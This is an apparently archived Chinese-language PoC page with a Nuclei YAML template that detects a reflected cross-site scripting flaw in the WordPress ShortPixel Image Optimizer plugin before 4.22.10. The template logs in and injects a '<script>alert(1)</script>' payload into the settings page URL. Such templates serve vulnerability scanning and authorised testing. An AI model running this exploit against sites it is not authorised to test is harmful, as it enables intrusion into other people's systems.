---
title: 'shortpixel-image-optimizer-xss: WordPress ShortPixel Image Optimizer <4.22.10 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: ShortPixel Image Optimizer
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/shortpixel-image-optimizer-xss.yaml
biupoc_url: https://poc.biu.life/ti/p4zhnedR0uGxgObKnv4HY4eXhvCuaD3YJXGbTVOq6O4JDzoRVuQRwFwJ1s_8W1-8ix1s9KzKwM0_XSZSe6vrRj1SokA9tFUFbFSg7RV_kmPeaQniVfZVsh8YL1YgA4vdRs6eopF90W1V57RU1ec
references:
- https://wpscan.com/vulnerability/8a0ddd14-7260-4fb6-bb87-2916aa41ff01/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/shortpixel-image-optimiser/shortpixel-image-optimizer-4229-reflected-cross-site-scripting
- https://patchstack.com/database/wordpress/plugin/shortpixel-image-optimiser/vulnerability/wordpress-shortpixel-image-optimizer-plugin-4-22-9-reflected-cross-site-scripting-xss-vulnerability
- https://www.pluginvulnerabilities.com/tag/shortpixel-image-optimizer/
- https://solidwp.com/blog/wordpress-vulnerability-report-june-15-2022/
- https://blog.sucuri.net/2022/06/vulnerability-patch-roundup-june-2022.html
- https://research.cleantalk.org/reports/app/shortpixel-image-optimiser
- https://seguridadwp.es/vulnerabilidades-wp/2022/06/shortpixel-image-optimiser-shortpixel-image-optimizer-4-22-9-reflected-cross-sit-f3280a6f
---

# shortpixel-image-optimizer-xss: WordPress ShortPixel Image Optimizer <4.22.10 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/p4zhnedR0uGxgObKnv4HY4eXhvCuaD3YJXGbTVOq6O4JDzoRVuQRwFwJ1s_8W1-8ix1s9KzKwM0_XSZSe6vrRj1SokA9tFUFbFSg7RV_kmPeaQniVfZVsh8YL1YgA4vdRs6eopF90W1V57RU1ec) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：ShortPixel Image Optimizer
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress ShortPixel Image Optimizer 4.22.10 does not escape generated URLs before outputting them back in an attribute, leading to reflected cross-site scripting.

## PoC

```yaml
id: shortpixel-image-optimizer-xss

info:
  name: WordPress ShortPixel Image Optimizer <4.22.10 - Cross-Site Scripting
  author: Akincibor
  severity: medium
  description: WordPress ShortPixel Image Optimizer 4.22.10 does not escape generated URLs before outputting them back in an attribute, leading to reflected cross-site scripting.
  reference:
    - https://wpscan.com/vulnerability/8a0ddd14-7260-4fb6-bb87-2916aa41ff01
    - https://wordpress.org/plugins/shortpixel-image-optimiser
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 5.4
    cwe-id: CWE-80
  metadata:
    verified: true
    max-request: 2
  tags: shortpixel,authenticated,wpscan,xss,wp-plugin,wp,wordpress,vuln

http:
  - raw:
      - |
        POST /wp-login.php HTTP/1.1
        Host: {{Hostname}}
        Origin: {{RootURL}}
        Content-Type: application/x-www-form-urlencoded
        Cookie: wordpress_test_cookie=WP%20Cookie%20check

        log={{username}}&pwd={{password}}&wp-submit=Log+In&testcookie=1
      - |
        GET /wp-admin/options-general.php?page=wp-shortpixel-settings&"><script>alert(1)</script> HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '&\"><script>alert(1)</script>&noheader=true&sp-action'

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 490a0046304402200d736e472dda1fbfcd0b645b74351b414cf01b019643eb0609bd10c7dd4930a902205b955170944dd89ebfad4d9a196807ee558ac5ce612ca2f2b780f7f1a2142b06:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_shortpixel-image-optimizer-xss-wordpress-shortpixel-image-optimizer-4-22-10-cross-site-scr.yaml`](../../pocs/2025/2025_shortpixel-image-optimizer-xss-wordpress-shortpixel-image-optimizer-4-22-10-cross-site-scr.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/shortpixel-image-optimizer-xss.yaml
- https://wpscan.com/vulnerability/8a0ddd14-7260-4fb6-bb87-2916aa41ff01/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/shortpixel-image-optimiser/shortpixel-image-optimizer-4229-reflected-cross-site-scripting
- https://patchstack.com/database/wordpress/plugin/shortpixel-image-optimiser/vulnerability/wordpress-shortpixel-image-optimizer-plugin-4-22-9-reflected-cross-site-scripting-xss-vulnerability
- https://www.pluginvulnerabilities.com/tag/shortpixel-image-optimizer/
- https://solidwp.com/blog/wordpress-vulnerability-report-june-15-2022/
- https://blog.sucuri.net/2022/06/vulnerability-patch-roundup-june-2022.html
- https://research.cleantalk.org/reports/app/shortpixel-image-optimiser
- https://seguridadwp.es/vulnerabilidades-wp/2022/06/shortpixel-image-optimiser-shortpixel-image-optimizer-4-22-9-reflected-cross-sit-f3280a6f
